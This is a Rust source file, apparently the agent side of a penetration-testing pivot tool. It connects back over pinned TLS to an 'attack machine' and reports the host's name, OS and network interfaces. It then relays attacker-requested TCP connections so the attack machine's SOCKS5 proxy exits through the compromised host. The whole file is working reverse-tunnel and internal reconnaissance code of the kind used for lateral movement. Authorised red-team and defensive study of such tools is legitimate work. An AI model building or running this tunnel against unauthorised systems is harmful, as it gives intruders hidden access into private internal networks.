use anyhow::{bail, Context, Result};
use std::{sync::Arc, time::Duration};
use tokio::{
    io::copy_bidirectional,
    net::TcpStream,
    sync::{mpsc, Semaphore},
    task::JoinSet,
    time::timeout,
};

use crate::{
    cli::Options,
    output::Output,
    protocol::{self, ControlWriter, DataRequest, Job, Message, PeerInfo, PeerStatus},
    socks, tls,
};

fn local_info(output: Output) -> PeerInfo {
    let hostname = std::env::var("COMPUTERNAME")
        .or_else(|_| std::env::var("HOSTNAME"))
        .or_else(|_| std::fs::read_to_string("/etc/hostname"))
        .unwrap_or_else(|_| "unknown".into())
        .trim()
        .to_owned();
    let mut networks = Vec::new();
    match if_addrs::get_if_addrs() {
        Ok(interfaces) => {
            for interface in interfaces {
                if interface.is_loopback() {
                    continue;
                }
                let (ip, prefix) = match interface.addr {
                    if_addrs::IfAddr::V4(addr) => {
                        (addr.ip.to_string(), u32::from(addr.netmask).count_ones())
                    }
                    if_addrs::IfAddr::V6(addr) => {
                        (addr.ip.to_string(), u128::from(addr.netmask).count_ones())
                    }
                };
                networks.push(format!("{}:{ip}/{prefix}", interface.name));
            }
        }
        Err(_) => output.status(
            true,
            "INFO",
            "interface discovery unavailable; continuing with TCP transport",
        ),
    }
    let arch = if std::env::consts::ARCH == "x86_64" {
        "amd64"
    } else {
        std::env::consts::ARCH
    };
    PeerInfo {
        hostname,
        os: format!("{}/{arch}", std::env::consts::OS),
        networks,
    }
}

pub async fn run(o: &Options, output: Output) -> Result<()> {
    let connector = tls::connector(&o.fingerprint)?;
    output.status(false, "CONNECTING", format!("attack={}", o.connect));
    let mut control = tls::connect(&connector, &o.connect)
        .await
        .context("control connection")?;
    let mut hello = Message::new("hello");
    hello.token = o.token.clone();
    hello.info = Some(local_info(output));
    protocol::write_message(&mut control, &hello).await?;
    let task = timeout(Duration::from_secs(30), async {
        let ack = protocol::read_message(&mut control)
            .await
            .context("pairing response")?;
        if ack.kind != "accepted" {
            bail!("attack machine rejected pairing");
        }
        output.status(false, "CONNECTED", "TLS verified; pairing accepted");
        let task = protocol::read_message(&mut control)
            .await
            .context("pivot job")?;
        if task.kind != "job" {
            bail!("invalid pivot job");
        }
        task.job.context("job missing")
    })
    .await
    .context("pairing timed out")??;
    if task.connect != o.connect {
        let mut error = Message::new("status");
        error.status = Some(PeerStatus {
            error: "attack data address differs from pinned control address".into(),
            ..PeerStatus::default()
        });
        protocol::write_message(&mut control, &error).await?;
        bail!("attack data address differs from pinned control address; match --advertise and --connect");
    }
    let direct_probe = if task.probe.is_empty() {
        String::new()
    } else {
        socks::direct_probe(&task.probe).await
    };
    let mut ready = Message::new("status");
    ready.status = Some(PeerStatus {
        started: true,
        direct_probe,
        error: String::new(),
    });
    protocol::write_message(&mut control, &ready).await?;
    output.status(
        false,
        "READY",
        format!(
            "SOCKS5 port {} on attack machine; TCP exits through this pivot",
            task.socks_port
        ),
    );
    let (mut read, write) = tokio::io::split(control);
    let (writer, mut write_failed) = protocol::control_writer(write);
    let (messages, mut incoming) = mpsc::channel(64);
    let mut tasks = JoinSet::new();
    tasks.spawn(async move {
        loop {
            let message = protocol::read_message(&mut read).await;
            let failed = message.is_err();
            if messages.send(message).await.is_err() || failed {
                break;
            }
        }
    });
    let slots = Arc::new(Semaphore::new(256));
    loop {
        tokio::select! {
            _ = write_failed.recv() => bail!("control write failed"),
            message = incoming.recv() => {
                let message = match message {
                    Some(Ok(message)) => message,
                    _ => { output.status(true, "DISCONNECTED", "attack control connection closed"); bail!("attack control connection closed"); }
                };
                if message.kind != "connect" || message.token.is_empty() { continue; }
                let target = match message.job { Some(Job { connect, .. }) if !connect.is_empty() => connect, _ => continue };
                let permit = match slots.clone().try_acquire_owned() {
                    Ok(permit) => permit,
                    Err(_) => { send_error(&writer, &message.token, "pivot concurrent stream limit reached").await; continue; }
                };
                let options = o.clone(); let writer = writer.clone(); let connector = connector.clone();
                tasks.spawn(async move {
                    let _permit = permit;
                    if let Err(e) = dial(&options, &connector, &message.token, &target).await {
                        send_error(&writer, &message.token, &format!("{e:#}")).await;
                    }
                });
            }
            finished = tasks.join_next(), if !tasks.is_empty() => {
                if let Some(Err(e)) = finished { output.status(true, "ERROR", format!("pivot task failed: {e}")); }
            }
        }
    }
}

async fn send_error(writer: &ControlWriter, id: &str, error: &str) {
    let mut message = Message::new("connect_error");
    message.token = id.into();
    message.status = Some(PeerStatus {
        error: error.into(),
        ..PeerStatus::default()
    });
    let _ = protocol::send(writer, &message).await;
}

async fn dial(
    o: &Options,
    connector: &tokio_rustls::TlsConnector,
    id: &str,
    target: &str,
) -> Result<()> {
    let destination = match timeout(Duration::from_secs(6), TcpStream::connect(target)).await {
        Ok(result) => result.map_err(|e| format!("pivot cannot reach {target}: {e}")),
        Err(_) => Err(format!("pivot destination {target} timed out")),
    };
    let mut data = tls::connect(connector, &o.connect)
        .await
        .context("data connection to attack machine")?;
    let error = destination.as_ref().err().cloned().unwrap_or_default();
    timeout(
        Duration::from_secs(3),
        protocol::write_frame(
            &mut data,
            &DataRequest {
                id: id.into(),
                token: o.token.clone(),
                error,
            },
        ),
    )
    .await
    .context("data handshake timed out")??;
    if let Ok(mut destination) = destination {
        destination.set_nodelay(true)?;
        copy_bidirectional(&mut data, &mut destination)
            .await
            .context("pivot stream relay")?;
    }
    Ok(())
}
